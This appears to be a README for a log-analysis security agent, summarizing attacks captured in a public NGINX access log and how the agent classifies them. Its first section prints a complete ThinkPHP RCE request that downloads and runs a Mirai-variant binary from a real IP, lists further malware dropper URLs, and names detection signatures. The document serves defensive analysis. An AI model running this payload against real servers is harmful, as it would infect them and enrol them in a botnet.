# Threat Findings

This document summarizes the real-world attacks the agent detected in the
[zanbil.ir NGINX access log](https://www.kaggle.com/datasets/eliasdabbas/web-server-access-logs)
(Kaggle). These are **genuine attacks captured in production traffic** in
January 2019 — not synthetic test data. The bundled `sample_access.log` contains
a representative slice so the detections are reproducible out of the box.

---

## 1. ThinkPHP RCE → Mirai botnet infection (Critical)

**The dominant threat in this log.** Dozens of source IPs sent the same
remote-code-execution payload exploiting the ThinkPHP 5.x
`invokefunction` vulnerability:

```
GET /index.php?s=/index/\think\app/invokefunction
    &function=call_user_func_array&vars[0]=shell_exec
    &vars[1][]='wget http://185.244.25.221/bins/Yowai.x86 -O /tmp/Yowai;
                chmod 777 /tmp/Yowai; /tmp/Yowai Yowai.x86'
```

**What it does:** abuses `call_user_func_array` → `shell_exec` to run an
arbitrary shell command. The command downloads an architecture-specific ELF
binary into `/tmp`, makes it executable, and runs it — enrolling the server
into an IoT botnet.

**Malware families observed** (distinct droppers pulled from the full log):

| Family | Sample payload URL |
|--------|--------------------|
| Yowai (Mirai variant) | `http://185.244.25.221/bins/Yowai.x86` |
| Tsunami / Kaiten | `http://178.128.245.144/bins/Tsunami.x86` |
| Solstice | `http://108.61.86.94/bins/Solstice.mips` |
| Scorpion | `http://178.62.46.134/tom/Scorpion.x86` |
| Karu / rift / Solar | `.../bins/{Karu.mips, rift.x86, Solar.mips}` |

The multi-architecture targeting (`.x86`, `.mips`, `.arm`) is a Mirai hallmark —
the loader tries several CPU builds to maximize infection across IoT devices.

**How the agent flags it:** `log_parser.py` matches command-injection
signatures (`invokefunction`, `shell_exec`, `call_user_func_array`, `wget`,
`chmod 777`, `.x86/.mips/.arm`) against each request and classifies the source
as `rce_exploit` at **critical** severity — these outrank every other signal in
prioritization because they target code execution.

**Recommended action:** block at the WAF, confirm the ThinkPHP endpoint returns
4xx (not executed), and inspect `/tmp` for dropped binaries.

---

## 2. WordPress login / admin scanning (High)

Repeated automated requests to `/wp-login.php` and `/wp-admin` from clients
spoofing an old Firefox user-agent:

```
GET /wp-login.php HTTP/1.1  →  301 / 404
```

The target site is **not** a WordPress site, so these are untargeted bot sweeps
probing for a common CMS to brute-force. Detected as `vulnerability_scan`.

---

## 3. Sensitive-path / config probing (High)

Scanners requesting files that should never be web-reachable:
`/.env`, `/.git/config`, `/phpmyadmin`, `/xmlrpc.php`, `/vendor/phpunit/...`.
A single IP hitting several of these in sequence is classified as a
`vulnerability_scan`.

---

## 4. High-rate / anomalous-origin traffic (Low–Medium)

Individual IPs issuing hundreds–thousands of requests per minute. The agent
**suppresses declared search-engine crawlers** (Googlebot, Bingbot, AhrefsBot,
etc.) to cut false positives, and caps the weight of raw request rate so a noisy
but benign client never outranks a genuine exploit. Remaining outliers are
surfaced as `dos_suspected` / `anomalous_origin` for analyst review.

---

## Detection summary

| Threat type | Severity | Primary signal |
|-------------|----------|----------------|
| `rce_exploit` | critical | command-injection / botnet-dropper payloads |
| `brute_force` | high → critical if a login succeeds after failures | 401/403 burst on auth paths |
| `vulnerability_scan` | high | probes for `/.env`, `/wp-login`, `/.git`, … |
| `dos_suspected` | low–medium | sustained request rate above threshold |
| `anomalous_origin` | low | blank / rotating user-agents |

> Threat intelligence note: the payload URLs and binary names above are real
> indicators of compromise (IOCs) from 2019-era Mirai campaigns. They are
> documented here for defensive/educational purposes only.
